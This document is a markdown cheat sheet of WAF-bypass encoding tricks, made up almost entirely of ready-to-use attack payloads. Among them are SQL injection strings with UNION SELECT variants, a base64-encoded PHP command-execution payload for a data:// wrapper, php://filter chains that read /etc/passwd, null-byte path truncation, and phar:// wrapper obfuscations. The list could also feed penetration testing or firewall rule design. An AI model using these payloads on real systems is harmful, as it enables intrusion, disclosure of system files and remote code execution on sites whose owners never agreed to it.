# Encoding Tricks for WAF Bypass

## URL Encoding

```bash
# Single encode
' → %27
" → %22
< → %3c
> → %3e
/ → %2f
\ → %5c
; → %3b
= → %3d
& → %26
| → %7c
( → %28
) → %29

# Double encode
% → %25
%27 → %2527
%22 → %2522
%3c → %253c
```

## Mixed Encoding

```bash
# Mix encoded and plain text
' OR %271%27=%271
%27 OR '1'=%271
' OR %271'='1%27

# Partial keyword encoding
SEL%45CT → SELECT
UNI%4fN → UNION
```

## Unicode Encoding

```bash
# Fullwidth characters (U+FF01 to U+FF5E)
＇ → U+FF07 (fullwidth apostrophe）
＂ → U+FF02 (fullwidth quotation mark)
＜ → U+FF1C (fullwidth less-than)
＞ → U+FF1E (fullwidth greater-than)

# Homoglyphs (look similar, different codepoints)
＇ → U+02BC (modifier letter apostrophe)
՚ → U+055A (armenian apostrophe)
ʼ → U+02BB (modifier letter turned comma)
```

## HTML Entity Encoding

```bash
&#39; → apostrophe
&#34; → quotation mark
&#60; → less than
&#62; → greater than
&#47; → forward slash
&#92; → backslash

# Hex entities
&#x27; → apostrophe
&#x22; → quotation mark
&#x3c; → less than
&#x3e; → greater than
```

## Base64 Encoding

```bash
# For data: wrapper
echo -n '<?php system("id"); ?>' | base64
# → PD9waHAgc3lzdGVtKCJpZCIpOyA/Pg==

# Use in payload
data://text/plain;base64,PD9waHAgc3lzdGVtKCJpZCIpOyA/Pg==
```

## Hex Encoding

```bash
# MySQL hex string
0x27204f52202731273d2731  → ' OR '1'='1

# Use in SQLi
SELECT * FROM users WHERE id = 0x31 UNION SELECT 1,2,3--
```

## PHP Filter Chain

```bash
# When php://filter is blocked, try chained filters
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/read=convert.base64-encode/resource=/etc/passwd
php://filter/string.rot13/resource=/etc/passwd
php://filter/string.toupper/resource=/etc/passwd

# Chain multiple filters
php://filter/convert.base64-encode|convert.base64-encode/resource=/etc/passwd
```

## Null Byte Injection

```bash
# Null byte to truncate paths (PHP < 5.3.4)
/etc/passwd%00.jpg
/etc/passwd%00.php
index.php%00.jpg

# Null byte in SQL
%00' OR '1'='1
%00 UNION SELECT 1,2,3--
```

## Case Manipulation

```bash
# SQL keywords
SeLeCt, UnIoN, InSeRt, UpDaTe, DeLeTe, WhErE, AnD, Or

# PHP wrappers
Php://filter, PHP://filter, pHp://filter

# File paths
/etc/Passwd, /ETC/PASSWD
```

## Separator Bypass

```bash
# Replace spaces with:
%09 → tab
%0a → newline
%0d → carriage return
%0b → vertical tab
%0c → form feed
/**/ → SQL comment
+ → URL encoded space

# Replace AND/OR with:
%26%26 → &&
|| → OR
! → NOT
```

## Keyword Obfuscation

```bash
# Insert comments in SQL keywords
SEL/**/ECT
UN/**/ION
IN/**/SERT
UP/**/DATE
DE/**/LETE

# Use MySQL function names
CHAR(39) → apostrophe
CONCAT() → string concatenation
0x → hex prefix
```

## PHP Object Injection Bypass

```bash
# When phar:// is blocked:

# Try with different wrappers
compress.zlib://payload
compress.bzip2://payload
convert.base64-encode://payload

# Try with URL encoding
phar%3A%2F%2Fpath%2Fto%2Ffile

# Try with double encoding
phar%253A%252F%252Fpath%252Fto%252Ffile

# Try with path traversal
phar://./path/to/file
phar://../path/to/file
```
